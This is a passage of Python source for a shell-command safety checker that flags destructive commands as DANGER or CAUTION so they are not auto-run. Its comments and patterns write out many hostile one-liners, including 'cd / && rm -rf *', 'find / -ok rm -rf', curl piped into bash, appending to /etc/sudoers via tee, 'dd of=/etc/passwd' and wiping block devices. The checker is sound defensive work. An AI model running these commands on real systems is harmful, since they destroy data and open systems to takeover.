def _every_branch(filter_re: re.Pattern, clause: str) -> bool:
    """Does each `-o`/`,` branch of the expression carry a filter of its own?"""
    return all(filter_re.search(branch) for branch in _FIND_OR_RE.split(clause))


def _find_narrowed(clause: str) -> bool:
    return _every_branch(_FIND_NARROWING_RE, clause)


def _find_name_filtered(clause: str) -> bool:
    return _every_branch(_FIND_NAME_FILTER_RE, clause)


def _find_root_findings(roots: list[str], narrowed: bool, label: str) -> list[tuple[str, str]]:
    """The worst finding over all roots, so `/` counts in `find /mnt / -name x`."""
    found = []
    for a in roots:
        crit, why = _is_critical(a)
        if crit:
            sev = "CAUTION" if narrowed and _norm_path(a) != "/" else "DANGER"
            if sev == "DANGER":
                return [(sev, f"{label}: {why}")]
            found.append((sev, f"{label}: {why}"))
    return found[:1]


def _find_into_xargs_delete(pipeline: list[str], commands: list[list[str]],
                            cd_seen: bool) -> list[tuple[str, str]]:
    """Judge `find ROOT ... | xargs rm` like `find ROOT ... -exec rm {} +`."""
    out: list[tuple[str, str]] = []
    for i, toks in enumerate(commands[:-1]):
        downstream = commands[i + 1]
        if not toks or not downstream or _executable_name(toks[0]) != "find":
            continue
        verb = _executable_name(downstream[0])
        # Search the raw clause: xargs can sit in a string (`env -S 'xargs rm'`).
        if verb not in DESTRUCTIVE_VERBS or not re.search(r"\bxargs\b", pipeline[i + 1]):
            continue
        roots = _find_roots(toks[1:])
        label = f"find | xargs {verb}"
        found = _find_root_findings(roots, _find_narrowed(pipeline[i]), label)
        out.extend(found)
        # rmdir only removes empty directories.
        if (not found and verb != "rmdir" and not cd_seen and not _find_name_filtered(pipeline[i])
                and (not roots or all(r in (".", "./") for r in roots))):
            out.append(("DANGER", f"{label}: deletes under the current directory with no "
                                  "name/path filter to limit it"))
    return out


def check(command: str, scoped: bool | None = None, depth: int = 0) -> list[tuple[str, str]]:
    """Return [(severity, reason)]. Empty means nothing flagged.

    severity is "DANGER" (never auto-run) or "CAUTION" (warn only). `scoped`
    and `depth` are for nested commands, see _check_nested.
    """
    if not command or not command.strip():
        return []
    if depth > _MAX_NESTING:
        return [("DANGER", "nested too deeply to check")]
    command = command[:_MAX_COMMAND_CHARS]
    clean = _normalize_shell_input(_strip_control(command))
    # Placeholders are documentation, not shell syntax: the `>` inside
    # `docker exec -it <container-id> sh` was once read as a redirect into /bin.
    scan = PLACEHOLDER_RE.sub("PLACEHOLDER", clean)

    findings = _check_nested(scan, scoped, depth)
    # Whether each clause has a `cd` before it. A later one changes nothing.
    clauses = [clause for clause, _ in _split_top_level(scan)]
    after_cd, seen = [], scoped is True
    for clause in clauses:
        after_cd.append(seen)
        toks = _strip_command_prefixes(_tokenize(clause))
        if toks and _executable_name(toks[0]) == "cd":
            seen = len(toks) > 1
    for pat, why in WHOLE_DANGER:
        if pat.search(scan):
            findings.append(("DANGER", why))
    for pat, why in WHOLE_CAUTION:
        if pat.search(scan):
            findings.append(("CAUTION", why))

    # Regexes correctly catch the common `curl | bash` spelling, but executable
    # paths and wrappers are semantic no-ops: `| /bin/bash`, `| env bash`, and
    # `| sudo /usr/bin/python3 -` execute the same bytes. Tokenize each top-level
    # pipeline, strip those prefixes, and compare executable basenames.
    for pipeline in _pipelines(scan):
        if _find_feeds_splitting_xargs(pipeline):
            findings.append(("CAUTION", XARGS_SPLIT_WHY))
        commands = [_strip_command_prefixes(_tokenize(clause)) for clause in pipeline]
        if any(toks and toks[0] == _UNPARSEABLE_ENV_SPLIT for toks in commands):
            findings.append(("DANGER", "env -S string could not be safely parsed"))
        if any(toks and toks[0] == _UNPARSEABLE_WRAPPER_OPTION for toks in commands):
            findings.append(("DANGER", "abbreviated wrapper option could not be safely parsed"))
        cd_before = after_cd[clauses.index(pipeline[0])] if pipeline[0] in clauses else True
        findings.extend(_find_into_xargs_delete(pipeline, commands, cd_before))
        for i, toks in enumerate(commands[:-1]):
            if not toks or _executable_name(toks[0]) not in {"curl", "wget"}:
                continue
            for downstream in commands[i + 1:]:
                if not downstream:
                    continue
                interpreter = _executable_name(downstream[0])
                if _is_code_interpreter(interpreter):
                    why = ("pipes remote content straight into a shell"
                           if interpreter in SHELL_RUNNERS
                           else "pipes remote content straight into an interpreter")
                    findings.append(("DANGER", why))
                    break

    # `cd / && rm -rf *` is identical in effect to `rm -rf /`, but judging each
    # segment in isolation sees only a harmless-looking `rm -rf *`. Track a cd
    # into a critical directory so later segments are read in that light.
    cwd_is_critical = False
    cwd_ascended = False
    # A THIRD audit found that a bare `rm -rf *` (or `find . -exec rm`) with NO
    # preceding `cd` at all was invisible: the glob-in-critical-dir rule only
    # fires once a `cd` has established a *known* directory. "start fresh in
    # this directory" / "wipe this folder clean" produce exactly this, and it
    # deletes everything in whatever directory the user happens to be in when
    # they run it -- unknown, unscoped, and potentially $HOME. Once a `cd`
    # (anywhere, even to somewhere harmless) has explicitly named a
    # subdirectory, that ambiguity is gone, which is why `cd ./build &&
    # rm -rf *` is deliberately still clean below -- the user picked the
    # directory on purpose.
    cd_seen = scoped is True

    for seg in split_segments(scan):
        toks = _strip_command_prefixes(_tokenize(seg))
        if not toks:
            continue
        if toks[0] == _UNPARSEABLE_ENV_SPLIT:
            findings.append(("DANGER", "env -S string could not be safely parsed"))
            continue
        if toks[0] == _UNPARSEABLE_WRAPPER_OPTION:
            findings.append(("DANGER", "abbreviated wrapper option could not be safely parsed"))
            continue

        # A command name produced by substitution (`$(echo rm) -rf /`) can
        # never be resolved statically -- shlex does not group `$( ... )` as
        # one token at all, so the "verb" here is literally the substring
        # `$(echo`. This cannot be fixed generically (that is the eval/base64
        # class the module's docstring already disclaims), but it can at
        # least be surfaced rather than silently judged as an unknown, inert verb.
        if re.search(r"\$\(|`", toks[0]):
            findings.append(("CAUTION",
                              "command name comes from a substitution"
                              " -- cannot verify what will run"))
            continue

        verb = _executable_name(toks[0])

        # `bash -c "<command>"` hides the whole command inside a string argument.
        # Shells accept option bundles, so `bash -lc` and `sh -xc` carry the same
        # command-string semantics as a standalone `-c`.
        if verb in SHELL_RUNNERS:
            if command_string := _shell_command_string(verb, toks[1:]):
                findings.extend(check(command_string, depth=depth + 1))

        # `eval STRING` is bash's other "run this text as a command" form.
        # Only the single-string case is handled -- `eval $(cmd)` builds the
        # string dynamically and is the same unresolvable-substitution problem
        # as above, not something a static check can chase.
        if verb == "eval" and toks[1:]:
            findings.extend(check(" ".join(toks[1:]), depth=depth + 1))
            continue

        args = toks[1:]
        flags = _flags(toks)

        # rsync --delete whose DESTINATION is critical is a different matter.
        if verb == "rsync" and any(a == "--delete" or a.startswith("--delete") for a in args):
            positional = [a for a in args if not a.startswith("-")]
            if positional:
                crit, why = _is_critical(positional[-1])
                if crit:
                    findings.append(("DANGER", f"rsync --delete into a critical path: {why}"))

        if verb == "cd":
            target = next((a for a in args if not a.startswith("-")), None)
            if target is not None:
                crit, _ = _is_critical(target)
                cwd_is_critical = crit
                # An ascent leaves the CWD above where the user started, which
                # is unresolvable here. Sticky: `cd .. && cd subdir` is still
                # somewhere above the origin.
                if ".." in target.split("/"):
                    cwd_ascended = True
                elif target.startswith("/"):
                    cwd_ascended = False   # absolute cd re-anchors the path
            cd_seen = bool(args)       # a bare `cd` goes home
            continue

        if verb in DESTRUCTIVE_VERBS:
            hit = False
            for a in args:
                crit, why = _is_critical(a)
                if crit:
                    findings.append(("DANGER", f"{verb}: {why}"))
                    hit = True
                    break
            # The block-device regex misses a quoted verb (`s'h'red /dev/sda`).
            if not hit and verb == "shred" and any(
                    re.match(r"/dev/(sd|nvme|hd|vd|mmcblk)", a) for a in args):
                findings.append(("DANGER", "wipes a block device"))
                hit = True
            if not hit and cwd_is_critical and any(
                    ch in a for a in args if not a.startswith("-") for ch in "*?["):
                findings.append(
                    ("DANGER", f"{verb}: glob in a critical directory entered by an earlier cd"))
                hit = True
            if not hit and cwd_ascended and any(
                    ch in a for a in args if not a.startswith("-") for ch in "*?["):
                # `cd .. && cd .. && rm -rf *` reached neither guard: `..` is
                # not a critical path so cwd_is_critical stayed False, and
                # cd_seen being True disabled the unscoped-CWD rule below. The
                # directory two levels above an unknown CWD is exactly as
                # unknowable as the CWD itself.
                findings.append(("DANGER",
                    f"{verb}: glob delete in a directory reached by 'cd ..' -- the target is "
                    f"a parent of where you started, which this cannot resolve"))
                hit = True
            if not hit and not cd_seen and ("r" in flags or "R" in flags):
                # No `cd` at all means the real CWD is whatever directory the
                # user happened to be in -- unknown to this checker, and
                # possibly $HOME or a project root. `*`/`.`/`./*` as the ONLY
                # target, with no subdirectory named and no filename filter,
                # is the same "delete everything, wherever this runs" shape as
                # `rm -rf /`, just without a literal critical path to match.
                positional = [a for a in args if not a.startswith("-")]
                if positional and all(p in ("*", ".", "./", "./*") for p in positional):
                    findings.append(("DANGER",
                        f"{verb}: recursive delete of the current directory (unknown -- no "
                        f"preceding cd) with no subdirectory or name filter to limit it"))
            if not hit:
                # Placeholder targets (`/path/to/file`) are not literally
                # critical paths, so the destructive-verb check above finds
                # nothing -- but whatever real path the user substitutes gets
                # deleted with zero further warning beyond "you forgot to fill
                # in the template". Surface both: the placeholder CAUTION
                # (added later) never suppresses this.
                for a in args:
                    if not a.startswith("-") and (
                            PLACEHOLDER_RE.fullmatch(a) or PLACEHOLDER_HINT.search(a)):
                        findings.append(("DANGER",
                            f"{verb}: target is a placeholder -- whatever real path you substitute "
                            f"will be permanently deleted"))
                        break
        elif verb == "find":
            # `-ok` is `-exec` with a per-file y/n prompt -- still deletes
            # everything the user says yes to, and `find / -ok rm -rf {} \;`
            # passed clean because only `-exec` was in the pattern.
            deletes = bool(re.search(
                r"-delete\b|-(?:exec|ok)\w*\s+(sudo\s+)?(rm|shred|truncate)\b", seg))
            # `-exec chmod/chown/chgrp` over a critical root is not a delete,
            # so the delete branch never inspected it. Re-permissioning every
            # file under / is not undone by re-running anything, so it ranks
            # with the deletes rather than with the CAUTIONs.
            repermissions = bool(re.search(
                r"-(?:exec|ok)\w*\s+(sudo\s+)?(chmod|chown|chgrp)\b", seg))
            if deletes or repermissions:
                verb_label = "find + delete" if deletes else "find + chmod/chown"
                roots = _find_roots(args)
                # A narrowing predicate is the difference between "erase all
                # system logs" and the ordinary `find /var/log -mtime +7
                # -delete` log rotation. Both root at a critical path, so
                # without this the routine one is DANGER and never auto-runs --
                # exactly the noise this module exists to avoid. `/` itself is
                # never downgraded: no filter makes `find / -delete` routine.
                found = _find_root_findings(roots, _find_narrowed(seg), verb_label)
                findings.extend(found)
                if not found and not cd_seen and deletes:
                    # Same "unrestricted, unscoped delete" shape as bare
                    # `rm -rf *`: search root is the CWD itself (implicit or
                    # explicit `.`) and there is no -name/-path/-regex filter
                    # narrowing which files that hits.
                    has_filter = _find_name_filtered(seg)
                    root_is_cwd = not roots or all(r in (".", "./") for r in roots)
                    if root_is_cwd and not has_filter:
                        findings.append(("DANGER",
                            "find + delete: recursive delete under the current directory "
                            "with no name/path filter to limit it"))
        elif verb in MOVE_VERBS:
            # Moving a system tree away is as destructive as deleting it.
            if verb == "mv" and args:
                crit, why = _is_critical(args[0])
                if crit:
                    findings.append(("DANGER", f"mv: {why}"))
        elif verb in PERM_VERBS:
            # The first positional argument to chmod/chown/chgrp is the MODE or
            # OWNER spec (`755`, `$USER:$USER`), never a path -- checking it too
            # meant `chown -R $USER:$USER ./project`, one of the commonest ops
            # one-liners there is, was flagged DANGER because $USER looked like
            # an unresolvable path target. So the scan starts at [1:].
            #
            # Recursion is what makes this catastrophic, but it is not what
            # makes it wrong: `chmod 777 /etc` has no -R and still opens every
            # file directly in /etc to the world, while only the exact string
            # `chmod 000 /` was caught before. The target is now checked with or
            # without -R, and -R is reported when present.
            positional = [a for a in args if not a.startswith("-")]
            recursive = "r" in flags or "R" in flags
            for a in positional[1:]:
                crit, why = _is_critical(a)
                # Without -R, chmod touches exactly one path, so an unresolved
                # variable is not the `rm -rf $EMPTY/` hazard that rule exists
                # for: an empty expansion just makes chmod error out. Keeping it
                # flagged made `chmod 600 $FILE`, an everyday scripting idiom,
                # read as DANGER. With -R the variable can still expand to a
                # tree root, so it stays.
                if crit and not recursive and "unexpanded variable" in why:
                    continue
                if crit:
                    findings.append(("DANGER", f"{verb}{' -R' if recursive else ''}: {why}"))
                    break
        elif verb == "ln":
            # `ln -f` overwrites (does not merge with) an existing destination.
            if ("f" in flags) and args:
                crit, why = _is_critical(args[-1])
                if crit:
                    findings.append(("DANGER", f"ln -f: {why} (replaced by the new link)"))
        elif verb == "install":
            # install(1) creates/truncates its destination unconditionally.
            if args:
                crit, why = _is_critical(args[-1])
                if crit:
                    findings.append(("DANGER", f"install: {why}"))
        elif verb in ("wipefs", "blkdiscard", "sgdisk") and args:
            if any(re.search(r"/dev/(sd|nvme|hd|vd|mmcblk)", a) for a in args):
                findings.append(("DANGER", f"{verb}: wipes a block device"))
        elif verb == "tee":
            # CRITICAL_FILES was only ever consulted for delete/truncate verbs
            # and the whole-command `>`/truncate regexes -- never for a WRITE
            # reaching the same file through a pipe, e.g.
            # `echo "..." | sudo tee -a /etc/sudoers`. tee always writes its
            # named file (append or not), so any critical-file argument is a
            # hit regardless of -a.
            for a in args:
                crit, why = _is_critical(a)
                if crit:
                    findings.append(("DANGER", f"tee: {why} (written to by tee)"))
                    break
        elif verb == "dd":
            # The existing dd rule only covers `of=/dev/...` (block devices).
            # `dd of=/etc/passwd` overwrites a critical FILE the same way and
            # was invisible to it.
            for a in args:
                if a.startswith("of="):
                    crit, why = _is_critical(a[3:])
                    if crit:
                        findings.append(("DANGER", f"dd: {why} (overwritten by dd)"))
                    break

        # `>|` is the force-clobber redirect; match it alongside the plain form.
        if re.search(r"(^|\s)(>|>>)\|?\s*/(etc|usr|var|boot|lib|sbin|bin)/", seg):
            findings.append(("CAUTION", "writes to a system directory"))

    if PLACEHOLDER_RE.search(clean) or PLACEHOLDER_HINT.search(clean):
        findings.append(("CAUTION", "contains a placeholder -- replace it before running"))

    seen, out = set(), []
    for f in findings:
        if f not in seen:
            seen.add(f)
            out.append(f)
    return out


def worst(findings) -> str | None:
    if any(s == "DANGER" for s, _ in findings):
        return "DANGER"
    if findings:
        return "CAUTION"
    return None
